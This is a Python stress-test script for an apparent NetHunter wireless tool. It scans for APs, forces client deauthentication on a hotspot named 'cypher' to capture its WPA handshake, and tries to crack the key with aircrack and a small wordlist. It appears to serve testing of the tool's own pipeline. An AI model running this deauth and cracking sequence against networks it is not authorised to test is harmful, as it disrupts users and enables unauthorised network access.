import os, glob, time, sys
from importlib.machinery import SourceFileLoader
nx = SourceFileLoader("nexhunt", "/usr/local/bin/nexhunt").load_module()

REPORT = "/sdcard/nethunter/stress-report.txt"
lines = []
def out(s=""):
    print(s); lines.append(str(s))
def flush():
    try:
        with open(REPORT, "w") as f:
            f.write("\n".join(lines) + "\n")
    except OSError:
        pass

TARGET_SSID = "cypher"

def _dump_pids():
    pids = []
    for p in os.listdir("/proc"):
        if not p.isdigit():
            continue
        try:
            with open("/proc/%s/comm" % p) as f:
                if f.read().strip() == "tcpdump":
                    pids.append(p)
        except (IOError, OSError):
            pass
    return pids or "none"

nx._apply_phone_timezone()
out("===== nexhunt stress test  %s =====" % time.strftime("%Y-%m-%d %H:%M:%S %Z"))

# --- Phase 0: preflight ---
out("\n[0] preflight")
probs = nx.preflight(check_monitor=True)
out("    result: %s" % (probs or "OK"))
nx.log_event("preflight", "ok" if not probs else "problems")
flush()

# --- Phase 1: repeated scans (pipeline + monitor persistence + scratch leak) ---
out("\n[1] scan x3 (ch 1-11)")
nx.monitor_on()
real_nex = nx._nex; m2 = {"n": 0}
def counting(*a):
    if a and a[0] == "-m2": m2["n"] += 1
    return real_nex(*a)
nx._nex = counting
seen_aps = {}
for i in range(3):
    aps, clients = nx.scan(channels=range(1, 12), dwell=2)
    seen_aps.update(aps)
    out("    pass %d: %2d APs, %2d clients, monitor=%s" % (i+1, len(aps), len(clients), nx.monitor_state()))
    nx.log_event("scan", "ok")
nx._nex = real_nex
out("    monitor re-asserts across 3 scans: %d (0 = persisted cleanly)" % m2["n"])
out("    scratch leaks in /tmp: %s" % (glob.glob("/tmp/nexhunt_*") or "none"))
out("    total unique APs seen: %d" % len(seen_aps))
flush()

# --- Phase 2: locate target hotspot ---
out("\n[2] locate '%s'" % TARGET_SSID)
target = None
for bssid, info in seen_aps.items():
    ssid = (info.get("ssid") or "")
    ch = info.get("channel")
    if TARGET_SSID.lower() in ssid.lower() and ch and int(ch) <= 14:
        target = {"bssid": bssid, "channel": int(ch), "ssid": ssid}
        break
if target:
    out("    found: %s  bssid=%s  ch=%s" % (target["ssid"], target["bssid"], target["channel"]))
else:
    out("    NOT found on 2.4GHz. SSIDs seen: %s" %
        sorted(set((i.get("ssid") or "?") for i in seen_aps.values())))
flush()

# --- Phase 3: handshake capture (deauth) on the target ---
out("\n[3] handshake capture (deauth) on '%s'" % TARGET_SSID)
pcap = None
if target:
    t0 = time.time()
    pcap = nx.capture_handshake(target, timeout_s=45, deauth_burst=20)
    dt = int(time.time() - t0)
    if pcap and os.path.exists(pcap):
        out("    CAPTURED 4-way in %ds -> %s (%d bytes)" % (dt, pcap, os.path.getsize(pcap)))
        nx.log_event("handshake", "saved", channel=target["channel"], path=pcap)
    else:
        out("    no complete handshake in %ds (needs a client on '%s' to reconnect)" % (dt, TARGET_SSID))
        nx.log_event("handshake", "none", channel=target["channel"])
    out("    tcpdump still running: %s" % _dump_pids())
    out("    scratch leaks after capture: %s" % (glob.glob("/tmp/nexhunt_hs_*") or "none"))
else:
    out("    skipped (target not found)")
flush()

# --- Phase 4: crack pipeline (verify aircrack runs) ---
out("\n[4] crack pipeline")
if pcap and os.path.exists(pcap):
    wl = "/root/_stress_wordlist.txt"
    with open(wl, "w") as f:
        f.write("\n".join(["password", "12345678", "letmein123", "cypher123", "testtest"]) + "\n")
    key = nx.crack(pcap, wl)
    out("    aircrack ran; key found: %s" % (repr(key) if key else "no (expected unless pw in tiny list)"))
    nx.log_event("crack", "key" if key else "nokey", path=pcap)
    os.remove(wl)
else:
    out("    skipped (no pcap to crack)")
flush()

# --- Phase 5: restore wifi ---
out("\n[5] restore wifi")
r = nx.restore_wifi()
out("    states: %s" % " -> ".join(r["states"]))
if r.get("failure_reason"): out("    note: %s" % r["failure_reason"])
flush()

# --- Phase 6: log + artifacts ---
out("\n[6] logs & artifacts")
out("    handshakes on disk: %s" % (glob.glob("/root/handshakes/*.pcap") or "none"))
out("    public log tail (%s):" % nx.PUBLIC_LOG_FILE)
try:
    with open(nx.PUBLIC_LOG_FILE) as f:
        for ln in f.read().splitlines()[-8:]:
            out("      " + ln)
except OSError as e:
    out("      (unreadable: %s)" % e)
out("\n===== end; report saved to %s =====" % REPORT)
flush()
